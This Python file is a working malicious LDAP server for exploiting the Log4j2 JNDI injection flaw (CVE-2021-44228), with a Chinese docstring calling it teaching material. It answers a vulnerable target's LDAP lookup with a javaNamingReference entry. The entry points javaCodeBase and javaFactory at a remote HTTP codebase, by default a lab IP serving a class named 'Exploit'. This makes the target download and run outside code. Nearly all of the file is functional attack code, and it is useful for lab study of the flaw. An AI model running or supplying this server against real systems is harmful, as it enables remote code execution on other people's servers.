#!/usr/bin/env python3
"""最小 LDAP 应答器（CVE-2021-44228 / Log4j2 JNDI 注入教学用）

目标（JDK 8u191 之前）的 JNDI lookup 连上来后：
  1. BindRequest  -> 回 BindResponse success
  2. SearchRequest -> 回 SearchResultEntry，属性里带 javaCodeBase + javaFactory，
     让目标自己去 codebase 下载并加载类（远程类加载）
  3. 再回 SearchResultDone success

用法:
  python3 ldap_server.py [codebase_url] [class_name]
默认:
  http://192.168.56.104:8000/  Exploit
"""
import socket
import sys
import threading

CODEBASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.56.104:8000/"
CLASSNAME = sys.argv[2] if len(sys.argv) > 2 else "Exploit"
LISTEN = ("0.0.0.0", 1389)


def enc_len(n):
    """BER 长度编码：<128 一字节，否则 0x80|字节数 + 长度"""
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def tlv(tag, value):
    return bytes([tag]) + enc_len(len(value)) + value


def int_tlv(n):
    if n == 0:
        return tlv(0x02, b"\x00")
    return tlv(0x02, n.to_bytes((n.bit_length() + 7) // 8, "big"))


def parse_tlv(buf, i):
    tag = buf[i]
    i += 1
    b = buf[i]
    i += 1
    if b & 0x80:
        n = b & 0x7F
        length = int.from_bytes(buf[i:i + n], "big")
        i += n
    else:
        length = b
    return tag, buf[i:i + length], i + length


def result_msg(msgid, app_tag, result_code=0):
    body = tlv(0x0A, bytes([result_code])) + tlv(0x04, b"") + tlv(0x04, b"")
    return tlv(0x30, int_tlv(msgid) + tlv(app_tag, body))


def entry_msg(msgid, dn):
    attrs = [
        ("objectClass", "javaNamingReference"),
        ("javaClassName", CLASSNAME),
        ("javaCodeBase", CODEBASE),
        ("javaFactory", CLASSNAME),
    ]
    attr_list = b""
    for k, v in attrs:
        attr_list += tlv(0x30, tlv(0x04, k.encode()) + tlv(0x31, tlv(0x04, v.encode())))
    entry = tlv(0x64, tlv(0x04, dn) + tlv(0x30, attr_list))
    return tlv(0x30, int_tlv(msgid) + entry)


def handle(conn, addr):
    try:
        while True:
            hdr = conn.recv(2)
            if len(hdr) < 2 or hdr[0] != 0x30:
                return
            b = hdr[1]
            if b & 0x80:
                n = b & 0x7F
                length = int.from_bytes(conn.recv(n), "big")
            else:
                length = b
            body = b""
            while len(body) < length:
                chunk = conn.recv(length - len(body))
                if not chunk:
                    return
                body += chunk
            _, mid_raw, pos = parse_tlv(body, 0)
            msgid = int.from_bytes(mid_raw, "big")
            op_tag, op_val, _ = parse_tlv(body, pos)
            if op_tag == 0x60:  # BindRequest
                conn.sendall(result_msg(msgid, 0x61))
            elif op_tag == 0x63:  # SearchRequest
                _, dn, _ = parse_tlv(op_val, 0)
                print(f"[ldap] {addr[0]} SearchRequest dn={dn.decode(errors='replace')!r}"
                      f" -> Reference {CLASSNAME} @ {CODEBASE}", flush=True)
                conn.sendall(entry_msg(msgid, dn))
                conn.sendall(result_msg(msgid, 0x65))
            elif op_tag == 0x42:  # UnbindRequest
                return
            else:
                print(f"[ldap] {addr[0]} 未处理 op=0x{op_tag:02x}", flush=True)
    except Exception as exc:  # 连接断了之类，不影响其他连接
        print(f"[ldap] {addr[0]} 异常: {exc}", flush=True)
    finally:
        conn.close()


def main():
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(LISTEN)
    srv.listen(50)
    print(f"[ldap] listening on {LISTEN[0]}:{LISTEN[1]}  codebase={CODEBASE}  class={CLASSNAME}",
          flush=True)
    while True:
        conn, addr = srv.accept()
        threading.Thread(target=handle, args=(conn, addr), daemon=True).start()


if __name__ == "__main__":
    main()
